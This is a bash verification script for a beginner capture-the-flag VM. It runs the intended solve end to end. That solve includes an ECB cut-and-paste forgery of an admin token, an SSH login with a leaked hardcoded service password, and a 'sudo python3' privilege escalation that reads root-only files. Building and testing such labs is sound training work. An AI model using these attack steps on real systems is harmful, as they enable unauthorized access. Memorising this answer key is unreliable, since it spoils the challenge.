#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2213
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Vault-Vouch-3!"
export FLAG_PREFIX="${FLAG_PREFIX:-HLC}"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ironveil-beginner-vaulttoken:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,3,4,5: VaultToken protocol, including the real ECB cut-and-paste forgery (guest loopback via python3) =="
PROTO_OUT=$(SSH "python3 - <<'PYEOF'
import socket

def recv_all(sock, timeout=1.0):
    sock.settimeout(timeout)
    data=b''
    try:
        while True:
            c=sock.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    return data

s = socket.create_connection(('127.0.0.1', 7422))
print(recv_all(s).decode(errors='replace'))

s.sendall(b'REGISTER admin\n')
r1 = recv_all(s).decode(errors='replace')
print(r1)
admin_block = r1.split('token: ')[1].strip()[:32]

s.sendall(b'STATUS\n')
print(recv_all(s).decode(errors='replace'))

s.sendall(b'REGISTER wrencast\n')
r2 = recv_all(s).decode(errors='replace')
print(r2)
my_token = r2.split('token: ')[1].strip()
my_username_block = my_token[:32]

s.sendall(f'WHOAMI {my_token}\n'.encode())
print(recv_all(s).decode(errors='replace'))

forged = my_username_block + admin_block
s.sendall(f'ADMIN {forged}\n'.encode())
print(recv_all(s).decode(errors='replace'))
PYEOF
")
F1=$(echo "$PROTO_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 1p)
F3=$(echo "$PROTO_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 2p)
F4=$(echo "$PROTO_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 3p)
F5=$(echo "$PROTO_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 4p)
check 1 "$F1"
check 3 "$F3"
check 4 "$F4"
check 5 "$F5"

echo "== Flag 2: strings on the compiled binary, no protocol interaction needed =="
F2=$(SSH "strings /opt/vaulttokend" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"

echo "== Flag 6-7: SSH foothold with the credential leaked by the forged ADMIN token =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_vaulttoken@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_vaulttoken@localhost cat notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'python3' GTFOBins escape =="
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_vaulttoken@localhost \"sudo python3 -c \\\"print(open('/var/log/vaulttoken_ops.log').read())\\\"\"" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flag 9-10: the same 'python3' escape, reading root's own files =="
ROOT_OUT=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_vaulttoken@localhost \"sudo python3 -c \\\"print(open('/root/audit_notes.txt').read()); print(open('/root/root.txt').read())\\\"\"")
F9=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 1p)
F10=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 2p)
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
